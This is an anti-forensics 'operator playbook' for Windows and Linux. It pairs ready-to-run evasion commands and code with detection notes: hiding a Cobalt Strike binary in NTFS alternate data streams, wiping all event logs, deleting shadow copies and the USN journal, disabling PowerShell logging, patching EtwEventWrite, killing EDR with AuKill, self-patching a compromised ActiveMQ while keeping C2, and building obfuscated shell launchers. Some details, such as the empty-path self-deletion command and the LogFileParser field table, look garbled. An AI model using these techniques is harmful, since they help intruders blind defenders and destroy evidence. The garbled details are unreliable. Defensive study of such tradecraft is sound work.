# Anti-Forensic Techniques — Operator Playbook

Windows/NTFS and Linux counter-forensics: timestamp tampering, artifact suppression, log/trace disabling, and stealth execution. Every action below is framed for an operator who needs to (a) perform the action, or (b) know what the action leaves behind so it can be hunted.

---

## NTFS Timestamp Anatomy

**When to use:** Baseline step for any NTFS triage — determines which timestamp sources to trust and which artifacts betray manipulation.

1. Read the MFT entry for the file of interest. Two attributes carry timestamps:
   - `$STANDARD_INFORMATION` — what Windows Explorer and most tools display.
   - `$FILE_NAME` — the raw directory-entry timestamps.
2. Both attributes hold four values: Modification, Access, Creation, and MFT entry change time (MACE / MACB).
3. Treat the pair as a cross-check: a divergence between the two attributes means one of them was rewritten.

| Source | Shows | Trustworthy? |
|---|---|---|
| `$STANDARD_INFORMATION` | Explorer, `dir`, most timeline tools | Only if compared against `$FILE_NAME` |
| `$FILE_NAME` | Raw NTFS directory entry | Second opinion |
| `$LogFile` | Metadata write-ahead log | Tamper-evident record of the write |
| `$UsnJrnl` | Volume change journal | Tamper-evident record of the write |
| Prefetch / UserAssist / ShimCache | Program execution | Independent of file timestamps |

---

## TimeStomp — Timestamp Tampering ($STANDARD_INFORMATION only)

**When to use:** Alter displayed file times without touching the directory entry — leaves a detectable mismatch.

1. Preconditions: NTFS volume, offline or live; tool writes to `$STANDARD_INFORMATION` only.
2. Set the target modification/access/creation/birth times on the file.
3. Detection: compare `$STANDARD_INFORMATION` against `$FILE_NAME`. TimeStomp leaves the two divergent.
4. Detection: the write itself appears in `$LogFile` and `$UsnJrnl`; correlate the file's MFT change time with the forged value.

---

## UsnJrnl — Volume Change Journal

**When to use:** Detect any file-system mutation regardless of timestamp forgery; the journal records the operation, not the forged clock.

1. Preconditions: NTFS journal enabled (`fsutil usn queryjournal`) and not deleted.
2. Export the journal to CSV with UsnJrnl2Csv.
3. Review entries for the target path; the journal shows the change even when timestamps were reset.

---

## $LogFile — Metadata Write-Ahead Log

**When to use:** Recover the true time of metadata edits; the log records when a change was actually written.

1. Preconditions: read access to the volume root; `$LogFile` is present on NTFS.
2. Parse with LogFileParser.
3. Correlate timestamps for the file. Field labels as reported by the parser:

| LogFileParser field | Time it represents |
|---|---|
| CTIME | File creation time |
| ATIME | File modification time |
| MTIME | MFT entry modification time |
| RTIME | File access time |

4. Detection: a gap between `$LogFile` write time and the on-disk `$STANDARD_INFORMATION` value confirms post-hoc timestamp rewriting.

---

## $STANDARD_INFORMATION / $FILE_NAME Mismatch Detection

**When to use:** Single best check for TimeStomp-style manipulation.

1. For each file of interest, extract all four timestamps from both attributes.
2. Flag any file where `$STANDARD_INFORMATION` != `$FILE_NAME` in any of the four fields.
3. Escalate to `$LogFile` / `$UsnJrnl` for the write history.

---

## Nanosecond-Precision Anomalies

**When to use:** Detect forged or copied timestamps — synthetic values often have zeroed sub-second fields.

1. NTFS timestamps have 100-nanosecond precision.
2. Enumerate timestamps for files; flag values like `2010-10-10 10:10:00.000:0000`.
3. A round nanosecond field on a diverse file set is a strong indicator of a scripted overwrite.
4. Note the contrast: genuine NTFS times carry arbitrary low-order digits.

---

## SetMace — Timestamp Tampering (Both Attributes)

**When to use:** Rewrite both `$STANDARD_INFORMATION` and `$FILE_NAME` to defeat the mismatch check.

1. Preconditions: **Windows Vista and later require the tool to run against a live OS** — offline modification of both attributes is not supported by SetMace; use a live-boot environment.
2. Apply the desired timestamps to both attributes on the target file.
3. Residual detection: the mismatch check passes, so rely on `$LogFile`, `$UsnJrnl`, and NTFS event/audit telemetry.

---

## Data Hiding in Slack Space

**When to use:** Conceal a payload inside the unused tail of the last cluster allocated to a file.

1. Preconditions: NTFS; slack space exists when a file occupies a partial cluster (the remainder of the final cluster stays unused until the file is deleted).
2. Write the payload into the slack region (e.g. with `slacker`).
3. Detection: `$LogFile` and `$UsnJrnl` show a data write to a region not covered by the file's allocation.
4. Recovery: carve the slack with FTK Imager; note that the recovered content may be obfuscated or encrypted — treat as ciphertext and try known-plaintext attacks.

---

## Alternate Data Streams (ADS)

**When to use:** Stage a second binary inside an innocuous host file (e.g. a PDF) to defeat signature scanners.

```
rem Hide cobalt.bin inside an ADS of a PDF
type cobalt.bin > report.pdf:win32res.dll
rem Execute directly
wmic process call create "cmd /c report.pdf:win32res.dll"
```

1. Enumerate streams during triage:

```
dir /R
Get-Item -Stream *
streams64.exe
```

2. Investigator note: copying the host file to FAT/exFAT or transferring it over SMB strips the hidden stream — the payload can be recovered that way.

---

## USB Device History Removal

**When to use:** Eliminate record of removable media introduction to the host.

1. Delete the USBSTOR device tree:

```
HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Enum\USBSTOR
```

2. Verify and remove residual entries with USBDeview.
3. Delete the driver-installation log:

```
C:\Windows\INF\setupapi.dev.log
```

4. Residual detection: `setupapi.dev.log` truncation, `Enum\USBSTOR` key deletions, and `Microsoft-Windows-DriverFrameworks-UserMode/DeviceInstall` events.

---

## UsbKill — USB Change Triggered Shutdown

**When to use:** Anti-tamper tripwire — shuts the machine down when USB ports change state.

1. Deploy a python-based UsbKill script on the target workstation with persistence.
2. Behavior: monitors USB port state; on change, powers the machine off.
3. Detection: inspect the running process list and enumerate every running python script's command line and file path; look for the script outside standard tooling locations.

---

## Live Linux from RAM

**When to use:** Operate without touching the disk — read-only intrusion leaves no on-disk artifacts.

1. Preconditions: ≥ the live image's RAM requirement; the host's NTFS volume is mounted **read-only** to avoid journal writes.
2. Detect: if the NTFS volume was mounted with **write** permissions, the mount operation is recorded in `$LogFile` / `$UsnJrnl`; a read-only mount leaves no trace beyond RAM and hardware state.

---

## Secure Deletion / Overwriting Free Space

**When to use:** Render previously written data unrecoverable from unallocated clusters.

```
cipher /w:C
```

1. Preconditions: `cipher /w:` needs administrative rights on the target volume and free space to work in.
2. Alternative: Eraser (schedules overwrite passes on files and free space).
3. Scope: this does not address journals, USN records, or filesystem metadata — see the log-clearing sections.

---

## Delayed Windows Self-Deletion

**When to use:** Remove a running binary that Windows has locked, without leaving the deletion command in an interactive shell history.

1. Hand deletion to a child `cmd.exe` and exit before it runs `del`, so the original process releases its image handle.
2. `choice` acts as the delay timer; quote the full path when it contains spaces.
3. Run as the direct argument to `cmd.exe` (not typed from an interactive cmd prompt) — use `&` and `>nul` rather than the escaped forms:

```
cmd.exe /C choice /C Y /N /D Y /T 6 ^>nul ^& Del /F /Q " "
```

4. Scope: this removes the directory entry only. It is **not** secure erasure and leaves execution, scheduled-task, filesystem-journal, and other forensic traces.
5. Hunt: short-lived `cmd.exe` children whose command line combines `choice /T`, `Del`, and the parent's image path.

---

## Disable UserAssist

**When to use:** Suppress the per-user record of executed executables (GUID-keyed run counts and timestamps).

1. Set both values to `0`:

```
HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackProgs
HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackEnabled
```

2. Clear the execution history subtree:

```
HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\
```

3. Residual detection: `UserAssist` key deletions, `Start_TrackProgs`/`Start_TrackEnabled` set to 0.

---

## Disable Prefetch

**When to use:** Remove the application-execution cache (`%SystemRoot%\Prefetch`) that names recently run binaries.

1. Open `regedit` and navigate to:

```
HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SessionManager\Memory Management\PrefetchParameters
```

2. Modify both `EnablePrefetcher` and `EnableSuperfetch` from `1` (or `3`) to `0`.
3. Reboot for the change to take effect.
4. Residual detection: `PrefetchParameters` value changes, and prefetch files for the binaries still in use.

---

## Disable Last Access Time Updates

**When to use:** Stop NTFS from recording folder last-access timestamps during browsing.

1. Open Registry Editor (`Regedit.exe`), go to:

```
HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\FileSystem
```

2. If `NtfsDisableLastAccessUpdate` does not exist, add it as a **DWORD** and set it to `1`.
3. Close Registry Editor and reboot.
4. Note: this also suppresses legitimate last-access evidence for the investigator.

---

## Shadow Copies

**When to use:** Deny the defender local rollback points and prior-version recovery.

1. Enumerate shadow copy storage:

```
vssadmin list shadowstorage
```

2. Delete the shadow copies:

```
vssadmin delete shadow
```

3. Disable the service: open `services` from the Start menu search box → **Volume Shadow Copy** → Properties → Startup type **Disabled** → Apply → OK.
4. Adjust what gets snapshotted via registry:

```
HKLM\SYSTEM\CurrentControlSet\Control\BackupRestore\FilesNotToSnapshot
```

5. Residual detection: `Volume Shadow Copy` service state, `vssadmin` usage, and missing restore points.

---

## Clear Windows Event Logs

**When to use:** Destroy recorded host telemetry after establishing persistence and covering tracks.

1. GUI: `Windows + R` → `eventvwr.msc` → expand **Windows Logs** → right-click each category → **Clear Log**.

2. Enumerate and clear every log from the command line:

```
for /F "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"
```

3. PowerShell equivalent:

```
Get-EventLog -LogName * | ForEach { Clear-EventLog $_.Log }
```

4. Residual detection: `eventvwr.msc` clear events, `wevtutil.exe cl` in process telemetry, `EventLog` channel clearing, and the `104`/`1102` event-log service events (which survive clearing when the audit policy is enabled).

---

## Disable Event Log Service

**When to use:** Stop new log generation rather than only clearing existing logs.

1. Set the service start value to disabled (manual / disabled = `4`):

```
reg add 'HKLM\SYSTEM\CurrentControlSet\Services\eventlog' /v Start /t REG_DWORD /d 4 /f
```

2. In the Services console, disable **Windows Event Log**.
3. Clear remaining channels:

```
wevtutil.exe cl
```

4. Residual detection: `eventlog` service `Start` value set to `4`; absence of new events on a busy host.

---

## Disable $UsnJrnl

**When to use:** Remove the NTFS change journal so future file-system mutations are not recorded.

```
fsutil usn deletejournal /d c:
```

1. Preconditions: administrative rights on the volume.
2. Effect: the journal stops recording changes; it does not remove existing journal data already captured elsewhere.
3. Residual detection: the journal no longer exists on a system that should have one — a strong indicator.

---

## PowerShell ScriptBlock and Module Logging

**When to use:** Suppress the richest PowerShell artifacts (events 4104/4105/4106 under `Microsoft-Windows-PowerShell/Operational`) on Windows 10/11 and Windows Server.

```
# Turn OFF ScriptBlock & Module logging (registry persistence)
New-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\PowerShell\3\PowerShellEngine" \
-Name EnableScriptBlockLogging -Value 0 -PropertyType DWord -Force
New-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging" \
-Name EnableModuleLogging -Value 0 -PropertyType DWord -Force

# In-memory wipe of recent PowerShell logs
Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' |
Remove-WinEvent # requires admin & Win11 23H2+
```

1. Preconditions: administrator for the registry writes; `Remove-WinEvent` requires admin **and Windows 11 23H2 or later**.
2. Ordering: disable logging first, then wipe — otherwise the wipe itself is logged.
3. Residual detection: monitor for writes to `EnableScriptBlockLogging` / `EnableModuleLogging` and high-volume `Remove-WinEvent` activity.

---

## ETW Patching (EtwEventWrite)

**When to use:** Blind EDR and agent telemetry by neutering Event Tracing for Windows in-process, without touching disk or the registry.

```
// 0xC3 = RET on x64
unsigned char patch[1] = { 0xC3 };
WriteProcessMemory(GetCurrentProcess(),
GetProcAddress(GetModuleHandleA("ntdll.dll"), "EtwEventWrite"),
patch, sizeof(patch), NULL);
```

1. Preconditions: x64 target for the single-byte `RET` patch; process must be able to write to its own `ntdll` page (W^X may block it).
2. Also targets `EtwEventWriteFull`; public PoCs (e.g. `EtwTiSwallow`) implement the same primitive in PowerShell or C++.
3. Scope: the patch is **process-local** — EDRs running in other processes still receive events.
4. Residual detection: compare in-memory `ntdll` against the on-disk copy; check for user-mode hooks; prefer kernel-side instrumentation.

---

## BYOVD and AuKill

**When to use:** Terminate or suspend EDR and forensic sensor processes before destructive activity (encryption, log destruction).

```
AuKill.exe -e "C:\Program Files\Windows Defender\MsMpEng.exe"
AuKill.exe -k CrowdStrike
```

1. Preconditions: the tool loads a signed-but-vulnerable driver (`procexp152.sys`); **enable the Microsoft vulnerable-driver blocklist (HVCI/SAC)** on the target to block the load.
2. Effect: EDR/sensor processes are suspended or killed; the driver is removed afterwards, leaving minimal artifacts.
3. Residual detection: alert on kernel-service creation from user-writable paths and on loading of known vulnerable drivers.

---

## Linux: Self-Patching Compromised Services

**When to use:** Close the exploited vulnerability in place — replace the vulnerable component with the legitimate upstream build so scanners report the host as patched while persistence and C2 remain.

1. Preconditions: root on the host; outbound access to the upstream artifact repository; ability to restart the service without losing the implant.
2. Example (ActiveMQ OpenWire RCE, CVE-2023-46604):

```
# ActiveMQ install root (adjust as needed)
AMQ_DIR=/opt/activemq
cd "$AMQ_DIR"/lib

# Fetch patched JARs from Maven Central (versions as appropriate)
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-client/5.18.3/activemq-client-5.18.3.jar
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-openwire-legacy/5.18.3/activemq-openwire-legacy-5.18.3.jar

# Remove vulnerable files and ensure the service uses the patched ones
rm -f activemq-client-5.18.2.jar activemq-openwire-legacy-5.18.2.jar || true
ln -sf activemq-client-5.18.3.jar activemq-client.jar
ln -sf activemq-openwire-legacy-5.18.3.jar activemq-openwire-legacy.jar

# Apply changes without removing persistence
systemctl restart activemq || service activemq restart
```

3. Hunt the patch-up as an anti-forensic self-remediation:
   - Package-manager verification — Debian/Ubuntu: `dpkg -V activemq`; RHEL/CentOS: `rpm -Va 'activemq*'`.
   - JAR versions on disk that the package manager does not own, or symlinks updated out of band.
   - Timeline of the install directory:

```
find "$AMQ_DIR" -type f -printf '%TY-%Tm-%Td %TH:%TM %p\n' | sort
```

   - Shell history / process telemetry showing `curl`/`wget` to `repo1.maven.org` or other artifact CDNs immediately after the initial exploitation.
   - Change-management: identify who applied the "patch" and why — presence of a patched version is not proof of remediation.

---

## Cloud C2 with Bearer Tokens and Anti-Analysis Stagers

**When to use:** Maintain resilient command-and-control while frustrating sandboxing and static analysis.

1. Package the loader as a password-protected PyInstaller ELF (encrypted PYZ, temporary extraction under `/_MEI*`).
   - Indicators: `PyInstaller`, `pyi-archive`, `PYZ-00.pyz`, `MEIPASS`; extraction to `/tmp/_MEI*` or a custom `--runtime-tmpdir`.
2. Use a cloud file service as the C2 transport with a hardcoded OAuth Bearer token.
   - Network markers: `api.dropboxapi.com`, `content.dropboxapi.com`, `Authorization: Bearer`.
   - Hunt: proxy/NetFlow/Zeek/Suricata for outbound HTTPS to those domains from servers that do not normally sync files.
3. Run a parallel channel via tunnelling (e.g. Cloudflare Tunnel `cloudflared`) so blocking one path does not sever access.
   - Host IOCs: `cloudflared` processes/units, config at `~/.cloudflared/*.json`, outbound 443 to Cloudflare edges.

---

## Linux Persistence and Hardening Rollback

**When to use:** Re-open access paths that hardening closed, while keeping the anti-forensic patch-up intact.

### Cron / Anacron stub tampering

```
for d in /etc/cron.*; do [ -f "$d/0anacron" ] && stat -c '%n %y %s' "$d/0anacron"; done
grep -R --line-number -E 'curl|wget|python|/bin/sh' /etc/cron.*/* 2>/dev/null
```

1. Hunt for edits to the `0anacron` stub in each `/etc/cron.*/` directory.

### SSH hardening rollback

```
grep -E '^\s*PermitRootLogin' /etc/ssh/sshd_config
```

1. Flag `PermitRootLogin yes` or any overly permissive value, plus altered default shells for low-privileged accounts.

### Interactive shells on system accounts

```
awk -F: '($7 ~ /bin\/(sh|bash|zsh)/ && $1 ~ /^(games|lp|sync|shutdown|halt|mail|operator)$/) {print}' /etc/passwd
```

1. Flag accounts such as `games` or `lp` holding an interactive shell.

### Short-named beacon artifacts

```
find / -maxdepth 3 -type f -regextype posix-extended -regex '.*/[A-Za-z]{8}$' \
-exec stat -c '%n %s %y' {} \; 2>/dev/null | sort
```

1. Hunt random 8-alphabetic-character files that also reach out to cloud C2.
2. Correlate these artifacts with external exposure and service-patching events to surface the anti-forensic self-remediation.

---

## Static Embedded-Shell Execution (HimitsuShell)

**When to use:** Run shell operations from a single static binary without spawning `/bin/sh` or separate utility processes, reducing child-process and `execve` visibility.

1. Preconditions: Linux x86_64; Docker for the build; input script must be named `launcher.sh` and copied into the container before compiling. The project targets POSIX shell syntax — Bash/Zsh scripts may fail; commands outside the built-in set fall back to the system shell.
2. Build and extract the launcher:

```
curl -LO https://github.com/HimitsuShell/Himitsu/releases/download/v2.1.0/himitsu_core_x86_64_linux_musl.tar.gz
docker load -i himitsu_core_x86_64_linux_musl.tar.gz
docker run --name himitsu_core -d -it himitsu_core
docker cp launcher.sh himitsu_core:/var/work/
docker exec himitsu_core /var/work/compile.sh
docker cp himitsu_core:/var/work/safeLauncher .
```

3. Hardening notes on the output: `compile.sh` encrypts the script with AES-256-CTR, encrypts the expiration value and intermediate keys/IVs with AES-256-CBC, converts the encrypted files into C arrays with `xxd -i`, and links with `lib.bc` using `-static -s`. The final key and IV are embedded — this resists casual static extraction, not a determined analyst.
4. Obfuscation passes: the default LLVM passes are `-sobf` and `-sub`. Edit `/var/work/compile.sh` to enable alternatives such as control-flow flattening (`fla`) or bogus control flow (`bcf`).
5. Residual detection: the wrapper process and its syscalls remain visible via kernel tracepoints — "invisible to kernel tracing" claims should not be taken literally. Test script compatibility before operational use.

---

## Quick Detection Matrix

| Action performed | Residual artifact |
|---|---|
| TimeStomp | `$STANDARD_INFORMATION` vs `$FILE_NAME` mismatch; `$LogFile`/`$UsnJrnl` write |
| SetMace | Write history in `$LogFile`/`$UsnJrnl` only |
| Slack-space hiding | `$LogFile`/`$UsnJrnl` data write; carved slack in FTK Imager |
| ADS staging | Enumerated NTFS streams; `wmic process call create` in telemetry |
| Disabled UserAssist / Prefetch / LastAccess | Registry values set to `0`/`1`; missing prefetch files |
| Shadow copy deletion | `Volume Shadow Copy` service state; `vssadmin` in telemetry |
| Event log clear/disable | `eventlog` service `Start=4`; `wevtutil` process events; 104/1102 |
| `fsutil usn deletejournal` | Missing journal on a system that should have one |
| ScriptBlock/module logging off | `EnableScriptBlockLogging`/`EnableModuleLogging` = 0 |
| ETW patch | In-memory `ntdll` != on-disk `ntdll` |
| AuKill | Kernel-service creation from user-writable path; vulnerable driver load |
| Self-patching Linux service | Unowned JAR versions, out-of-band symlinks, CDN fetch in history |
| Cloud C2 | `Authorization: Bearer` to Dropbox domains; `cloudflared` unit/process |
| HimitsuShell | Static musl binary, `PyInstaller`-style extraction, reduced child processes |
